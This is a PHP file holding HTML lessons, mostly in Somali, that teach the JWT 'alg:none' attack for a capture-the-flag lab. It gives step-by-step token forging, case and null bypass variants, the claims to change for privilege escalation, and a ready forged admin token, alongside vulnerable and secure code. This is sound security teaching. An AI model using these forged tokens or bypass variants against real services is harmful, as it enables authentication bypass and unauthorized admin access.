<?php
$__lessons = [];

$__lessons['lesson'] = <<<'HTMLEND'
<div class="ls">
<h3> Algorithm None Attack</h3>
<p><code class="ci">alg:none</code> attack waa JWT vulnerability-ga ugu classic. JWT spec-ka kowaad (RFC 7519) waxuu ogolaa "none" algorithm — signature la'aantiisa. Vulnerable servers-ku waxay aqbalaan token kasta oo alg=none leh — signature verification skip gareeyaan!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Algorithm None Attack</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Normal JWT:
  Header:  {"alg":"HS256","typ":"JWT"}
  Payload: {"sub":"1","role":"user"}
  Sig:     validSignature123

None Attack:
  Header:  {"alg":"none","typ":"JWT"}  ← Changed!
  Payload: {"sub":"1","role":"admin"}  ← Elevated!
  Sig:                                 ← Empty!

Full token: base64(header).base64(payload).
                                            ^ trailing dot, no sig!</code></pre></div>
<div class="ls">
<h3>🔧 Step-by-Step Attack</h3>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Attack Steps</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Step 1: Get valid JWT token (login)
  eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIiwicm9sZSI6InVzZXIifQ.sig

Step 2: Decode header, change alg
  Original: {"alg":"HS256","typ":"JWT"}
  Modified: {"alg":"none","typ":"JWT"}
  Encoded:  eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0

Step 3: Decode payload, elevate role
  Original: {"sub":"1","role":"user"}
  Modified: {"sub":"1","role":"admin"}
  Encoded:  eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0

Step 4: Combine with empty signature
  eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0.

Step 5: Send token → Admin access! 💥</code></pre></div>
<div class="ls">
<h3>📊 alg:none Variants</h3>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Bypass Variations</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Try all variants (some servers check case):
  "alg": "none"
  "alg": "None"
  "alg": "NONE"
  "alg": "nOnE"
  "alg": ""        ← empty string
  "alg": null      ← null value

Trailing dot variations:
  header.payload.
  header.payload    ← some parsers accept no dot</code></pre></div>
<div class="ib ib-danger"><span class="ib-icon">💀</span><div class="ib-body"><b>Real Impact:</b> Auth0 2015 — alg:none attack = admin bypass on all apps. $50k fix! Always whitelist algorithms server-side!</div></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Lab 5:</b> JWT token — alg "HS256" → "none" bedel, role "user" → "admin" bedel, signature tuur!</div></div>
HTMLEND;

$__lessons[1] = <<<'HTMLEND'
<div class="ls"><h3>📚 Algorithm None Attack</h3>
<p>alg:none attack: JWT header-ka alg value "none" ku bedel → signature verification skip gareey → payload kasta wuu aqbalaa! Server-ku vulnerable yahay hadduu alg parameter-ka validate lahayn.</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Attack Concept</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Vulnerable server logic:
  if token.alg == "none":
      skip_signature_verification()  ← BUG!
      return token.payload

  if token.alg == "HS256":
      verify HMAC signature

Secure server:
  if token.alg not in ["HS256", "RS256"]:
      reject()  ← Whitelist!</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> skip signature verification</div></div>
HTMLEND;

$__lessons[2] = <<<'HTMLEND'
<div class="ls"><h3>📚 Vulnerable Code</h3>
<p>Server-ka none attack u vulnerable ka dhigaa: algorithm check lahayn. Haddii server-ku user-provided algorithm-ka aamino = bypass! Library-yada qaarkood automatically "none" ogolyihiin.</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Vulnerable vs Secure</span><button class="cb-copy">⧉ Copy</button></div><pre><code>VULNERABLE (Python):
  jwt.decode(token, key, algorithms=None)
  # accepts ANY algorithm including none!

VULNERABLE (Node.js):
  jwt.verify(token, key, {algorithms: ['HS256','none']})

SECURE:
  jwt.decode(token, key, algorithms=['HS256'])
  # Whitelist ONLY expected algorithm!</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> accepts none algorithm — no validation</div></div>
HTMLEND;

$__lessons[3] = <<<'HTMLEND'
<div class="ls"><h3>📚 Payload Change</h3>
<p>None attack-ga marka alg bedeshid, payload-ka claims-ka role/admin/permissions bedel si aad privilege escalation u samaysid. Role claim "user" → "admin" = admin panel access!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Claims to Target</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Change role:
  {"role": "user"}   → {"role": "admin"}

Change admin flag:
  {"admin": false}   → {"admin": true}

Change user ID:
  {"sub": "1234"}    → {"sub": "1"}  (admin user!)

Change permissions:
  {"perms": []}      → {"perms": ["read","write","delete"]}</code></pre></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> role or user id — admin claims inject</div></div>
HTMLEND;

$__lessons[4] = <<<'HTMLEND'
<div class="ls"><h3>📚 Payload — None Attack</h3>
<p>Lab 5: alg bedel "none", role bedel "admin", signature tuur. Token-ka encode garei, lab-ka geli!</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Build None Token</span><button class="cb-copy">⧉ Copy</button></div><pre><code>Header (alg:none):
  {"alg":"none","typ":"JWT"}
  base64url → eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0

Payload (role:admin):
  {"sub":"1","role":"admin","iat":1700000000}
  base64url → eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0

Final token (empty sig):
  eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0.</code></pre></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Lab 5:</b> Token builder isticmaal — alg:none + role:admin!</div></div>
<div class="ib ib-info"><span class="ib-icon">💡</span><div class="ib-body"><b>Hint:</b> alg:none header</div></div>
HTMLEND;

$__lessons['flag'] = <<<'HTMLEND'
<div class="ls">
<h3>🚩 Lab 5 — Flag Hel</h3>
<p>Casharaka waa dhammaatay! Hadda lab-ka fur, payload geli, flag-ka copy garei.</p>
</div>
<div class="cb"><div class="cb-head"><span class="cb-lang">Payload</span><button class="cb-copy">⧉ Copy</button></div><pre><code>eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0.</code></pre></div>
<div class="ib ib-tip"><span class="ib-icon">🎯</span><div class="ib-body"><b>Tallaabada:</b> Lab 5 → alg:none token geli → admin access + flag!</div></div>
HTMLEND;

return $__lessons;